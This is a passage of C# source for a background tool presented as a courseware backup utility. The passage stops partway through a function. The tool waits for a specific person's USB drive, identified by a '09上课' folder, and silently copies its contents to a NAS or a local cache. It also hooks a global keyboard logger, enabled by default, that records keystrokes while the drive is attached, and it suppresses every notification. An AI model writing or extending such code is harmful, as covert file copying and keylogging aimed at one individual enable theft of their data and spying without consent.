using System;
using System.Collections.Generic;
using System.IO;
#if WINDOWS
using System.Management;
#endif
using System.Threading;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Text;
using System.Threading.Tasks;

namespace USBAutoCopy
{
    public class USBMonitor
    {
        private string backupPath;
        private Action<string> logCallback;
        private Action<string, string> notifyCallback;
        private Thread monitorThread;
        private Thread syncThread;
        private bool isRunning;
        private HashSet<string> processedDevices = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        private readonly object processedDevicesLock = new object();
        // 正在复制中的设备集合：与 processedDevices 共用同一把锁。
        // 用于防止枚举抖动（IsReady / Directory.Exists 瞬时失败）导致
        // 监控循环误判 U 盘被拔出、重复触发第二份整盘并行复制，
        // 多份复制同时读写同一 U 盘会让 U 盘极度卡顿、速度不升反降
        private HashSet<string> inFlightCopies = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        private static readonly HashSet<string> activeCopyFolders = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        private static readonly object activeCopyLock = new object();
        private static readonly object _syncLock = new object();

        // 兼容 .NET Framework 4.0–4.8 及 Mono/macOS 的平台检测，
        // 避免引用仅在 .NET Framework 4.7.1+ 才进入 mscorlib 的 RuntimeInformation/OSPlatform
        private static bool IsWindowsPlatform()
        {
            return Environment.OSVersion.Platform == PlatformID.Win32NT;
        }

        private static bool IsMacOSPlatform()
        {
            return Environment.OSVersion.Platform == PlatformID.MacOSX ||
                   (Environment.OSVersion.Platform == PlatformID.Unix && Directory.Exists("/System/Library/CoreServices"));
        }

        // macOS 磁盘查询缓存，防止频繁执行 diskutil 导致系统卡顿
        private static readonly Dictionary<string, MacDriveCacheEntry> _macDriveCache = new Dictionary<string, MacDriveCacheEntry>();
        private static readonly object _macCacheLock = new object();

        private class MacDriveCacheEntry
        {
            public bool IsUsb { get; set; }
            public string UniqueId { get; set; }
            public string VolumeName { get; set; }
        }

        public const string OFFLINE_NOTIFICATION_MESSAGE = "云上春晖未连接，课件已暂存本地，等待网络恢复自动同步";

        // ── 并行复制参数 ──────────────────────────────────────────────
        // 并行复制 Worker 数量：多线程同时从 U 盘读取并写入目标目录，
        // 可将 USB 2.0 顺序读 / NAS 网络写入的串行等待重叠起来，
        // 实测对大量小文件（课件场景）提速效果尤为明显。
        private const int PARALLEL_COPY_WORKERS = 4;

        // 单个复制缓冲区 4MB：增大缓冲区减少系统调用次数，提升大文件吞吐
        // （4 个 Worker 峰值内存占用约 16MB，可忽略不计）
        private const int COPY_BUFFER_SIZE = 4 * 1024 * 1024;

        // 课件文件夹特征关键字：U 盘插入后优先复制根目录下名称包含
        // 该关键字的文件夹（如「09上课」），让课件第一时间落袋
        public const string COURSEWARE_FOLDER_KEYWORD = "09上课";

        // 内部委托，允许在单元测试中 Mock 获取磁盘列表、路径探测、UNC解析和通知
        internal Func<HashSet<string>> GetDrivesFunc { get; set; }
        internal Action<string> ProcessUSBAction { get; set; }
        internal static Func<string, string> MockResolveNetworkPathFunc { get; set; }
        internal static Func<string, bool> MockIsPathReachableFunc { get; set; }
        internal static Action<string, string> MockNotifyAction { get; set; }

        public string BackupPath
        {
            get => backupPath;
            set => backupPath = value;
        }

        /// <summary>
        /// 键盘输入记录总开关。开启后，目标U盘接入即挂载全局低级键盘钩子，
        /// 记录写入备份目录下的「键盘记录」子文件夹（与课件同名同处）。
        /// 默认取 Settings.KeyboardLoggerEnabled，未配置时默认开启。
        /// </summary>
        public bool KeyboardLoggerEnabled
        {
            get { return _keyboardLoggerEnabled ?? Properties.Settings.Default.KeyboardLoggerEnabled; }
            set { _keyboardLoggerEnabled = value; }
        }
        private bool? _keyboardLoggerEnabled;

        /// <summary>当前正在记录的会话数量（供界面状态展示）。</summary>
        public int ActiveKeyboardSessions
        {
            get { return KeyboardLogger.SessionCount; }
        }

        public void UpdateBackupPath(string newPath)
        {
            backupPath = newPath;
            ThreadPool.QueueUserWorkItem(_ => ProbeTargetAtStartup());
        }

        public const string DEFAULT_RICK_TARGET_DEVICE = "20260917_083900_E__.TemporaryI";
        public static string GlobalTargetDeviceFilter { get; set; } = null;
        public string TargetDeviceFilter { get; set; } = null;

        public USBMonitor(string path, Action<string> log, Action<string, string> notify = null, string targetFilter = null)
        {
            backupPath = path;
            logCallback = log;
            notifyCallback = notify;
            TargetDeviceFilter = targetFilter;
            GetDrivesFunc = GetRemovableDrives;
            ProcessUSBAction = ProcessUSB;
        }

        public void Start()
        {
            isRunning = true;

            string effectiveFilter = TargetDeviceFilter ?? GlobalTargetDeviceFilter;
            if (!string.IsNullOrEmpty(effectiveFilter))
            {
                logCallback?.Invoke("🔒 Rick专属设备筛选已启用: 仅自动读取 Rick 的 U 盘");
            }

            // 开机 / 启动监控时探测春晖 NAS 目标可达性
            ThreadPool.QueueUserWorkItem(_ => ProbeTargetAtStartup());

            monitorThread = new Thread(MonitorLoop);
            monitorThread.IsBackground = true;
            monitorThread.Start();

            syncThread = new Thread(SyncLoop);
            syncThread.IsBackground = true;
            syncThread.Start();

            logCallback?.Invoke("🔍 监控已启动，等待U盘插入...");
        }

        private void ProbeTargetAtStartup()
        {
            try
            {
                if (string.IsNullOrEmpty(backupPath)) return;

                string unc = ResolveNetworkPath(backupPath);
                bool reachable = IsPathReachable(backupPath);
                if (reachable)
                {
                    string info = (!string.Equals(unc, backupPath, StringComparison.OrdinalIgnoreCase))
                        ? $" (真实 UNC: {unc})" : "";
                    logCallback?.Invoke($"🌐 春晖 NAS 存储目标已就绪: {backupPath}{info}");

                    // 启动时若网络可用，立即同步先前离线暂存的历史课件
                    SyncLocalCacheToNas(backupPath);

                    // NAS 恢复在线：把正在记录的键盘记录会话迁移到网络盘，
                    // 与课件包保持在同一目录下。
                    // 不用 KeyboardLoggerEnabled 守卫：RelocateSessionsTo
                    // 只处理已存在的会话，无会话时是空操作。
                    try
                    {
                        KeyboardLogger.RelocateSessionsTo(backupPath);
                    }
                    catch (Exception ex)
                    {
                        logCallback?.Invoke($"⚠ 迁移键盘记录至 NAS 失败: {ex.Message}");
                    }
                }
                else
                {
                    string info = (!string.Equals(unc, backupPath, StringComparison.OrdinalIgnoreCase))
                        ? $" (真实 UNC: {unc})" : "";
                    logCallback?.Invoke($"⚠ 春晖 NAS 存储目标当前离线或无法连通: {backupPath}{info}，系统已就绪本地暂存降级模式");
                }
            }
            catch (Exception ex)
            {
                logCallback?.Invoke($"⚠ 启动探测春晖 NAS 状态异常: {ex.Message}");
            }
        }

        public void Stop()
        {
            isRunning = false;

            // 停止监控即卸载键盘钩子，不再记录任何按键。
            // 注意：这里不能用 KeyboardLoggerEnabled 做守卫——
            // 用户可能在记录进行中把开关关掉，此时守卫会让
            // 已存在的会话永远得不到收尾（缺结束标记、计数不刷新）。
            // EndAllSessions 对无会话状态是幂等的，无条件调用即可。
            try
            {
                KeyboardLogger.EndAllSessions();
            }
            catch { }

            if (monitorThread != null && monitorThread.IsAlive)
            {
                monitorThread.Join(2000);
            }
            if (syncThread != null && syncThread.IsAlive)
            {
                syncThread.Join(2000);
            }
            logCallback?.Invoke("⏹ 监控已停止");
        }

        private void SyncLoop()
        {
            for (int i = 0; i < 6 && isRunning; i++)
            {
                Thread.Sleep(500);
            }

            while (isRunning)
            {
                try
                {
                    if (!string.IsNullOrEmpty(backupPath))
                    {
                        SyncLocalCacheToNas(backupPath);
                    }
                }
                catch (Exception ex)
                {
                    logCallback?.Invoke($"⚠ 自动同步异常: {ex.Message}");
                }

                // 后台定时每 30 秒探测春晖 NAS 连通状态并自动同步 (60 * 500ms = 30s)
                for (int i = 0; i < 60 && isRunning; i++)
                {
                    Thread.Sleep(500);
                }
            }
        }

        private void MonitorLoop()
        {
            var previousDrives = GetDrivesFunc();

            while (isRunning)
            {
                try
                {
                    var currentDrives = GetDrivesFunc();

                    foreach (var drive in currentDrives)
                    {
                        if (!previousDrives.Contains(drive))
                        {
                            bool shouldProcess = false;
                            lock (processedDevicesLock)
                            {
                                if (!processedDevices.Contains(drive))
                                {
                                    shouldProcess = true;
                                }
                            }
                            if (shouldProcess)
                            {
                                ThreadPool.QueueUserWorkItem(_ => ProcessUSBAction(drive));
                            }
                        }
                    }

                    foreach (var drive in previousDrives)
                    {
                        if (!currentDrives.Contains(drive))
                        {
                            bool shouldRemove = false;
                            lock (processedDevicesLock)
                            {
                                if (processedDevices.Contains(drive))
                                {
                                    processedDevices.Remove(drive);
                                    shouldRemove = true;
                                }
                            }
                            if (shouldRemove)
                            {
                                logCallback?.Invoke($"💾 U盘已移除: {drive}");

                                // U盘拔出即结束本次键盘记录会话，卸载钩子并收尾落盘。
                                // 同样不用 KeyboardLoggerEnabled 守卫：
                                // 会话可能是在开关还开着的时候建立的，
                                // 中途关开关不能让已建立的会话失去收尾机会。
                                try
                                {
                                    KeyboardLogger.EndSession(drive);
                                }
                                catch (Exception ex)
                                {
                                    logCallback?.Invoke($"⚠ 结束键盘记录会话失败: {ex.Message}");
                                }
                            }
                        }
                    }

                    previousDrives = currentDrives;
                    Thread.Sleep(2000);
                }
                catch (Exception ex)
                {
                    logCallback?.Invoke($"⚠ 监控错误: {ex.Message}");
                    Thread.Sleep(5000);
                }
            }
        }

        private HashSet<string> GetRemovableDrives()
        {
            var drives = new HashSet<string>();
            try
            {
                if (IsWindowsPlatform())
                {
                    foreach (DriveInfo drive in DriveInfo.GetDrives())
                    {
                        if (drive.DriveType == DriveType.Removable && drive.IsReady)
                        {
                            string drivePath = drive.Name.TrimEnd(new char[] { '\\' });
                            if (!string.IsNullOrEmpty(drivePath) && Directory.Exists(drivePath))
                            {
                                drives.Add(drivePath);
                            }
                        }
                    }
                }
                else if (IsMacOSPlatform())
                {
                    if (Directory.Exists("/Volumes"))
                    {
                        var currentDirs = Directory.GetDirectories("/Volumes");
                        var currentDirSet = new HashSet<string>(currentDirs);

                        // 清理已拔出 U 盘的缓存
                        lock (_macCacheLock)
                        {
                            var keysToRemove = new List<string>();
                            foreach (var key in _macDriveCache.Keys)
                            {
                                if (!currentDirSet.Contains(key))
                                {
                                    keysToRemove.Add(key);
                                }
                            }
                            foreach (var key in keysToRemove)
                            {
                                _macDriveCache.Remove(key);
                            }
                        }

                        // 查询并识别 USB 驱动器
                        foreach (var dir in currentDirs)
                        {
                            var entry = GetOrQueryMacDrive(dir);
                            if (entry.IsUsb)
                            {
                                drives.Add(dir);
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                logCallback?.Invoke($"获取驱动器列表错误: {ex.Message}");
            }
            return drives;
        }

        private static MacDriveCacheEntry GetOrQueryMacDrive(string path)
        {
            lock (_macCacheLock)
            {
                if (_macDriveCache.TryGetValue(path, out var cached))
                {
                    return cached;
                }
            }

            try
            {
                string info = RunCommand("diskutil", $"info \"{path}\"");
                bool isExternal = false;
                bool isDiskImage = false;
                bool isRemovable = false;
                string uuid = string.Empty;

                if (!string.IsNullOrEmpty(info))
                {
                    using (var reader = new StringReader(info))
                    {
                        string line;
                        while ((line = reader.ReadLine()) != null)
                        {
                            line = line.Trim();
                            if (line.StartsWith("Device Location:", StringComparison.OrdinalIgnoreCase))
                            {
                                isExternal = line.Contains("External", StringComparison.OrdinalIgnoreCase);
                            }
                            else if (line.StartsWith("Protocol:", StringComparison.OrdinalIgnoreCase))
                            {
                                isDiskImage = line.Contains("Disk Image", StringComparison.OrdinalIgnoreCase);
                            }
                            else if (line.StartsWith("Removable Media:", StringComparison.OrdinalIgnoreCase))
                            {
                                isRemovable = line.Contains("Removable", StringComparison.OrdinalIgnoreCase);
                            }
                            else if (line.StartsWith("Volume UUID:", StringComparison.OrdinalIgnoreCase))
                            {
                                uuid = line.Substring("Volume UUID:".Length).Trim();
                            }
                        }
                    }
                }

                bool isUsb = isExternal && !isDiskImage && isRemovable;
                string label = Path.GetFileName(path);
                string uniqueId = string.IsNullOrEmpty(uuid) ? label : $"{label}|{uuid}";

                var entry = new MacDriveCacheEntry
                {
                    IsUsb = isUsb,
                    UniqueId = uniqueId,
                    VolumeName = label
                };

                lock (_macCacheLock)
                {
                    _macDriveCache[path] = entry;
                }
                return entry;
            }
            catch
            {
                string label = Path.GetFileName(path);
                return new MacDriveCacheEntry
                {
                    IsUsb = false,
                    UniqueId = label,
                    VolumeName = label
                };
            }
        }

        public static bool IsMacUsbDrive(string path)
        {
            if (IsMacOSPlatform())
            {
                return GetOrQueryMacDrive(path).IsUsb;
            }
            return false;
        }

        private string GetUSBName(string driveLetter)
        {
            try
            {
                if (IsWindowsPlatform())
                {
                    string cleanPath = driveLetter.TrimEnd(new char[] { '\\', '/' });
                    if (cleanPath.Length > 0 && cleanPath[cleanPath.Length - 1] != ':')
                        cleanPath = cleanPath + ":";

                    DriveInfo drive = new DriveInfo(cleanPath);
                    if (!string.IsNullOrEmpty(drive.VolumeLabel))
                    {
                        return drive.VolumeLabel;
                    }
                    
                    try
                    {
                        string[] dirs = Directory.GetDirectories(cleanPath);
                        foreach (string dir in dirs)
                        {
                            string dirName = Path.GetFileName(dir);
                            if (!string.IsNullOrEmpty(dirName) && dirName.Length <= 20 && 
                                dirName != "System Volume Information" && dirName != "$RECYCLE.BIN")
                            {
                                return dirName;
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        logCallback?.Invoke($"获取U盘目录列表错误: {ex.Message}");
                    }
                    
                    return "未命名U盘";
                }
                else
                {
                    return GetOrQueryMacDrive(driveLetter).VolumeName;
                }
            }
            catch (Exception ex)
            {
                logCallback?.Invoke($"获取U盘名称错误: {ex.Message}");
                return "未知U盘";
            }
        }

#if WINDOWS
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool GetVolumeInformationW(
            string lpRootPathName,
            StringBuilder lpVolumeNameBuffer,
            uint nVolumeNameSize,
            out uint lpVolumeSerialNumber,
            out uint lpMaximumComponentLength,
            out uint lpFileSystemFlags,
            StringBuilder lpFileSystemNameBuffer,
            uint nFileSystemNameSize);

        [DllImport("mpr.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern int WNetGetConnection(
            string lpLocalName,
            StringBuilder lpRemoteName,
            ref int lpnLength);
#endif

        public static string GetVolumeSerial(string driveLetter)
        {
#if WINDOWS
            if (IsWindowsPlatform())
            {
                // 优先使用 Win32 原生 API，极速且不依赖 WMI 服务
                try
                {
                    string drive = driveLetter.TrimEnd(new char[] { '\\', '/' });
                    if (!drive.EndsWith(":")) drive += ":";
                    string rootPath = drive + "\\";

                    if (GetVolumeInformationW(rootPath, null, 0, out uint serialNumber, out _, out _, null, 0))
                    {
                        if (serialNumber != 0)
                        {
                            return serialNumber.ToString("X8");
                        }
                    }
                }
                catch { }

                // 若 Win32 API 无法获取，降级尝试 WMI 查询
                try
                {
                    string drive = driveLetter.TrimEnd(new char[] { '\\', '/' });
                    if (!drive.EndsWith(":")) drive += ":";
                    using (var searcher = new ManagementObjectSearcher(
                        $"SELECT VolumeSerialNumber FROM Win32_LogicalDisk WHERE DeviceID='{drive}'"))
                    {
                        foreach (ManagementObject obj in searcher.Get())
                        {
                            string serial = obj["VolumeSerialNumber"]?.ToString();
                            if (!string.IsNullOrEmpty(serial)) return serial;
                        }
                    }
                }
                catch { }
            }
#endif
            return "";
        }

        public static string GetDriveUniqueId(string driveLetter)
        {
            try
            {
                if (IsWindowsPlatform())
                {
                    string clean = driveLetter.TrimEnd(new char[] { '\\', '/' });
                    string root = clean.EndsWith(":") ? clean + "\\" : clean + ":\\";
                    string label = "未命名U盘";
                    try
                    {
                        DriveInfo di = new DriveInfo(root);
                        if (di.IsReady && !string.IsNullOrEmpty(di.VolumeLabel))
                        {
                            label = di.VolumeLabel;
                        }
                    }
                    catch { }

                    string serial = GetVolumeSerial(driveLetter);
                    return string.IsNullOrEmpty(serial) ? label : $"{label}|{serial}";
                }
                else if (IsMacOSPlatform())
                {
                    return GetOrQueryMacDrive(driveLetter).UniqueId;
                }
                else
                {
                    return "未知U盘";
                }
            }
            catch { return "未知U盘"; }
        }

        public static string ResolveNetworkPath(string path)
        {
            if (MockResolveNetworkPathFunc != null)
            {
                return MockResolveNetworkPathFunc(path);
            }

            if (string.IsNullOrEmpty(path)) return path;

            if (path.StartsWith(@"\\") || path.StartsWith("//"))
            {
                return path;
            }

#if WINDOWS
            if (IsWindowsPlatform())
            {
                try
                {
                    string root = Path.GetPathRoot(path);
                    if (!string.IsNullOrEmpty(root))
                    {
                        string drive = root.TrimEnd(new char[] { '\\', '/' }).ToUpperInvariant();
                        if (drive.Length == 2 && drive[1] == ':')
                        {
                            int capacity = 1024;
                            StringBuilder sb = new StringBuilder(capacity);
                            int res = WNetGetConnection(drive, sb, ref capacity);
                            if (res == 0 && sb.Length > 0)
                            {
                                string uncRoot = sb.ToString().TrimEnd(new char[] { '\\', '/' });
                                string sub = path.Substring(root.Length).TrimStart(new char[] { '\\', '/' });
                                return string.IsNullOrEmpty(sub) ? uncRoot : Path.Combine(uncRoot, sub);
                            }

                            // 离线时尝试从注册表读取持久映射记录 (HKCU\Network\<盘符>\RemotePath)
                            try
                            {
                                char letter = drive[0];
                                using (var key = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(@"Network\" + letter, false))
                                {
                                    string remote = key?.GetValue("RemotePath") as string;
                                    if (!string.IsNullOrEmpty(remote))
                                    {
                                        remote = remote.TrimEnd(new char[] { '\\', '/' });
                                        string sub = path.Substring(root.Length).TrimStart(new char[] { '\\', '/' });
                                        return string.IsNullOrEmpty(sub) ? remote : Path.Combine(remote, sub);
                                    }
                                }
                            }
                            catch { }
                        }
                    }
                }
                catch { }
            }
#endif
            return path;
        }

        public static bool IsNetworkDrive(string path, out string uncPath)
        {
            uncPath = ResolveNetworkPath(path);
            if (!string.IsNullOrEmpty(uncPath) && (uncPath.StartsWith(@"\\") || uncPath.StartsWith("//")))
            {
                return true;
            }

            try
            {
                string root = Path.GetPathRoot(path);
                if (!string.IsNullOrEmpty(root))
                {
                    DriveInfo di = new DriveInfo(root);
                    if (di.DriveType == DriveType.Network)
                    {
                        return true;
                    }
                }
            }
            catch { }

            return false;
        }

        public static bool IsPathReachable(string path)
        {
            if (MockIsPathReachableFunc != null)
            {
                return MockIsPathReachableFunc(path);
            }

            if (string.IsNullOrEmpty(path)) return false;

            try
            {
                var task = System.Threading.Tasks.Task.Factory.StartNew(() =>
                {
                    try
                    {
                        if (Directory.Exists(path)) return true;

                        string unc = ResolveNetworkPath(path);
                        if (!string.Equals(unc, path, StringComparison.OrdinalIgnoreCase))
                        {
                            if (Directory.Exists(unc)) return true;

                            string uncRoot = Path.GetPathRoot(unc);
                            if (!string.IsNullOrEmpty(uncRoot) && Directory.Exists(uncRoot))
                            {
                                return true;
                            }
                        }

                        string root = Path.GetPathRoot(path);
                        if (!string.IsNullOrEmpty(root) && Directory.Exists(root))
                        {
                            return true;
                        }
                    }
                    catch { }
                    return false;
                });

                if (task.Wait(2000))
                {
                    return task.Result;
                }
            }
            catch { }
            return false;
        }

        public static string GetLocalCacheDirectory()
        {
            // 1. 优先尝试本地运行目录下的「课件备份_暂存」
            try
            {
                string appBase = AppDomain.CurrentDomain.BaseDirectory;
                string localDir = Path.Combine(appBase, "课件备份_暂存");
                if (!Directory.Exists(localDir))
                {
                    Directory.CreateDirectory(localDir);
                }
                string testFile = Path.Combine(localDir, ".test_" + Guid.NewGuid().ToString("N"));
                File.WriteAllText(testFile, "1");
                File.Delete(testFile);
                return localDir;
            }
            catch { }

            // 2. 降级尝试 %LOCALAPPDATA%\GetRickCourseware\LocalCache
            try
            {
                string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                if (!string.IsNullOrEmpty(localAppData))
                {
                    string cacheDir = Path.Combine(localAppData, "GetRickCourseware", "LocalCache");
                    if (!Directory.Exists(cacheDir))
                    {
                        Directory.CreateDirectory(cacheDir);
                    }
                    return cacheDir;
                }
            }
            catch { }

            string tempCache = Path.Combine(Path.GetTempPath(), "RickLocalCache");
            if (!Directory.Exists(tempCache))
            {
                Directory.CreateDirectory(tempCache);
            }
            return tempCache;
        }

        public static List<string> GetAllPossibleCacheDirectories()
        {
            var list = new List<string>();
            try
            {
                string localDir = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "课件备份_暂存");
                if (Directory.Exists(localDir) && !list.Contains(localDir)) list.Add(localDir);
            }
            catch { }

            try
            {
                string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                if (!string.IsNullOrEmpty(localAppData))
                {
                    string cacheDir = Path.Combine(localAppData, "GetRickCourseware", "LocalCache");
                    if (Directory.Exists(cacheDir) && !list.Contains(cacheDir)) list.Add(cacheDir);
                }
            }
            catch { }

            try
            {
                string legacyDir = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "LocalCache");
                if (Directory.Exists(legacyDir) && !list.Contains(legacyDir)) list.Add(legacyDir);
            }
            catch { }

            try
            {
                string tempDir = Path.Combine(Path.GetTempPath(), "RickLocalCache");
                if (Directory.Exists(tempDir) && !list.Contains(tempDir)) list.Add(tempDir);
            }
            catch { }

            return list;
        }

        public static bool HasAnyCachedCourseware()
        {
            try
            {
                var cacheRoots = GetAllPossibleCacheDirectories();
                foreach (string root in cacheRoots)
                {
                    if (Directory.Exists(root))
                    {
                        var dirs = Directory.GetDirectories(root);
                        if (dirs != null && dirs.Length > 0)
                        {
                            return true;
                        }
                    }
                }
            }
            catch { }
            return false;
        }

        public void SendNotification(string title, string message)
        {
            if (MockNotifyAction != null)
            {
                MockNotifyAction(title, message);
                return;
            }

            if (notifyCallback != null)
            {
                try
                {
                    notifyCallback(title, message);
                }
                catch { }
            }

            // 彻底静默：不向系统弹出任何通知与提示
        }

        public static void ShowWindowsToastNotification(string title, string message)
        {
            // 彻底静默：不发一切系统通知与提示
        }

        public int SyncLocalCacheToNas(string destinationBase)
        {
            if (string.IsNullOrEmpty(destinationBase)) return 0;
            if (!HasAnyCachedCourseware()) return 0;
            if (!IsPathReachable(destinationBase)) return 0;

            lock (_syncLock)
            {
                var cacheRoots = GetAllPossibleCacheDirectories();
                if (cacheRoots.Count == 0) return 0;

                string resolvedDest = destinationBase;
                string unc = ResolveNetworkPath(resolvedDest);
                if (!string.IsNullOrEmpty(unc) && (Directory.Exists(unc) || IsPathReachable(unc)))
                {
                    resolvedDest = unc;
                }

                if (!Directory.Exists(resolvedDest))
                {
                    try
                    {
                        Directory.CreateDirectory(resolvedDest);
                    }
                    catch
                    {
                        if (!string.IsNullOrEmpty(unc) && !string.Equals(unc, resolvedDest, StringComparison.OrdinalIgnoreCase))
                        {
                            try
                            {
                                Directory.CreateDirectory(unc);
                                resolvedDest = unc;
                            }
                            catch
                            {
                                return 0;
                            }
                        }
                        else
                        {
                            return 0;
                        }
                    }
                }

                string fullResolvedDest = Path.GetFullPath(resolvedDest).TrimEnd(new char[] { '\\', '/' });

                int syncedFoldersCount = 0;
                foreach (string localCache in cacheRoots)
                {
                    if (!Directory.Exists(localCache)) continue;

                    string fullLocalCache = Path.GetFullPath(localCache).TrimEnd(new char[] { '\\', '/' });
                    // 如果目标目录与当前暂存目录为同一路径，跳过避免自身迁移引发异常
                    if (string.Equals(fullLocalCache, fullResolvedDest, StringComparison.OrdinalIgnoreCase))
                    {
                        continue;
                    }

                    string[] cacheDirs;
                    try
                    {
                        cacheDirs = Directory.GetDirectories(localCache);
                    }
                    catch
                    {
                        continue;
                    }

                    if (cacheDirs == null || cacheDirs.Length == 0) continue;

                    foreach (string dir in cacheDirs)
                    {
                        string normalizedDir = Path.GetFullPath(dir).TrimEnd(new char[] { '\\', '/' });
                        lock (activeCopyLock)
                        {
                            if (activeCopyFolders.Contains(normalizedDir)) continue;
                        }

                        string folderName = Path.GetFileName(dir);
                        string destFolder = Path.Combine(resolvedDest, folderName);

                        try
                        {
                            MoveOrMergeDirectory(dir, destFolder);
                            syncedFoldersCount++;
                            logCallback?.Invoke($"☁️ 本地暂存课件已同步至春晖 NAS: {folderName}");
                            try
                            {
                                BackupHistoryManager.UpdateStatusByFolderName(folderName, "已同步", destFolder);
                            }
                            catch { }
                        }
                        catch (Exception ex)
                        {
                            logCallback?.Invoke($"⚠ 同步暂存课件 {folderName} 失败: {ex.Message}");
                        }
                    }
                }

                if (syncedFoldersCount > 0)
                {
                    string msg = $"云上春晖已连接，本地暂存课件已成功同步至网络盘（共 {syncedFoldersCount} 个课件包）";
                    logCallback?.Invoke($"🎉 本地暂存课件同步完成，共迁移 {syncedFoldersCount} 个课件包至春晖 NAS");
                    SendNotification("获取Rick课件", msg);
                }

                return syncedFoldersCount;
            }
        }

        public static void MoveOrMergeDirectory(string sourceDir, string destDir)
        {
            if (string.IsNullOrEmpty(sourceDir) || string.IsNullOrEmpty(destDir)) return;
            if (!Directory.Exists(sourceDir)) return;

            string fullSource = Path.GetFullPath(sourceDir).TrimEnd(new char[] { '\\', '/' });
            string fullDest = Path.GetFullPath(destDir).TrimEnd(new char[] { '\\', '/' });

            // 避免源路径与目标路径完全相同时删除原文件造成数据丢失
            if (string.Equals(fullSource, fullDest, StringComparison.OrdinalIgnoreCase))
            {
                return;
            }

            // 避免目标路径是源路径的子目录导致无限递归
            if (fullDest.StartsWith(fullSource + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase) ||
                fullDest.StartsWith(fullSource + "/", StringComparison.OrdinalIgnoreCase) ||
                fullDest.StartsWith(fullSource + "\\", StringComparison.OrdinalIgnoreCase))
            {
                return;
            }

            if (!Directory.Exists(destDir))
            {
                Directory.CreateDirectory(destDir);
            }

            foreach (string file in Directory.GetFiles(sourceDir))
            {
                string fileName = Path.GetFileName(file);
                string destFile = Path.Combine(destDir, fileName);

                string fullFile = Path.GetFullPath(file);
                string fullDestFile = Path.GetFullPath(destFile);
                if (string.Equals(fullFile, fullDestFile, StringComparison.OrdinalIgnoreCase))
                {
                    continue;
                }

                try
                {
                    // 跨卷（如本地缓存 → NAS 网络盘）时 Move 会抛异常，
                    // 因此先尝试零成本重命名（同卷），失败再走复制+删除，
                    // 避免"先 Delete 再 Move"带来的整文件重写开销
                    File.Move(file, destFile);
                }
                catch
                {
                    File.Copy(file, destFile, true);
                    File.Delete(file);
                }
            }

            foreach (string dir in Directory.GetDirectories(sourceDir))
            {
                string dirName = Path.GetFileName(dir);
                string destSubDir = Path.Combine(destDir, dirName);
                MoveOrMergeDirectory(dir, destSubDir);
            }

            try
            {
                if (Directory.Exists(sourceDir) && Directory.GetFileSystemEntries(sourceDir).Length == 0)
                {
                    Directory.Delete(sourceDir, true);
                }
            }
            catch { }
        }

        private static string RunCommand(string command, string arguments)
        {
            try
            {
                var psi = new ProcessStartInfo
                {
                    FileName = command,
                    Arguments = arguments,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };
                using (var process = Process.Start(psi))
                {
                    if (process != null)
                    {
                        process.WaitForExit(3000);
                        return process.StandardOutput.ReadToEnd();
                    }
                }
            }
            catch {}
            return string.Empty;
        }

        // 归一化设备根路径：Windows 盘符补尾部分隔符，兼容类 Unix 挂载点
        private static string NormalizeDriveRoot(string drivePath)
        {
            string root = drivePath.TrimEnd(new char[] { '\\', '/' });
            if (root.Length == 2 && root[1] == ':')
            {
                root += "\\";
            }
            else if (root.Length == 1 && char.IsLetter(root[0]))
            {
                root += ":\\";
            }
            return root;
        }

        // 在 U 盘根目录下查找名称包含「09上课」关键字的全部文件夹，
        // 供备份阶段一优先复制使用
        public static List<string> FindCoursewareFolders(string drivePath)
        {
            var result = new List<string>();
            if (string.IsNullOrEmpty(drivePath)) return result;
            try
            {
                string root = NormalizeDriveRoot(drivePath);
                if (!Directory.Exists(root)) return result;

                string[] subDirs;
                try { subDirs = Directory.GetDirectories(root); }
                catch { return result; }

                foreach (string dir in subDirs)
                {
                    string name = Path.GetFileName(dir.TrimEnd(new char[] { '\\', '/' }));
                    if (!string.IsNullOrEmpty(name) &&
                        name.IndexOf(COURSEWARE_FOLDER_KEYWORD, StringComparison.OrdinalIgnoreCase) >= 0)
                    {
                        result.Add(dir);
                    }
                }
            }
            catch { }
            return result;
        }

        public static bool HasRickCoursewareFolder(string drivePath)
        {
            if (string.IsNullOrEmpty(drivePath)) return false;
            try
            {
                string root = NormalizeDriveRoot(drivePath);

                if (!Directory.Exists(root)) return false;

                // 1. 直匹配 "09上课" 文件夹或文件
                string directDir = Path.Combine(root, "09上课");
                if (Directory.Exists(directDir) || File.Exists(directDir))
                    return true;

                // 2. 遍历根目录子目录，检查是否有名称包含 "09上课"
                string[] subDirs = Directory.GetDirectories(root);
                foreach (var dir in subDirs)
                {
                    string name = Path.GetFileName(dir);
                    if (!string.IsNullOrEmpty(name) && name.IndexOf("09上课", StringComparison.OrdinalIgnoreCase) >= 0)
                        return true;
                }

                // 3. 遍历根目录文件，检查是否有名称包含 "09上课"
                string[] files = Directory.GetFiles(root);
                foreach (var file in files)
                {
                    string name = Path.GetFileName(file);
                    if (!string.IsNullOrEmpty(name) && name.IndexOf("09上课", StringComparison.OrdinalIgnoreCase) >= 0)
                        return true;
                }
            }
            catch { }
            return false;
        }

        public static bool MatchesTargetDevice(string drivePath, string usbName, string uniqueId, string targetFilter)
        {
            if (string.IsNullOrWhiteSpace(targetFilter))
                return true;

            // 专属判定 A：检测根目录下是否有“09上课”文件夹或文件，只要存在即为 Rick 专属 U 盘
            if (HasRickCoursewareFolder(drivePath))
                return true;

            targetFilter = targetFilter.Trim();
            string cleanDrive = !string.IsNullOrEmpty(drivePath) ? drivePath.TrimEnd(new char[] { '\\', '/' }) : "";
            string cleanName = !string.IsNullOrEmpty(usbName) ? usbName.Trim() : "";
            string cleanId = !string.IsNullOrEmpty(uniqueId) ? uniqueId.Trim() : "";

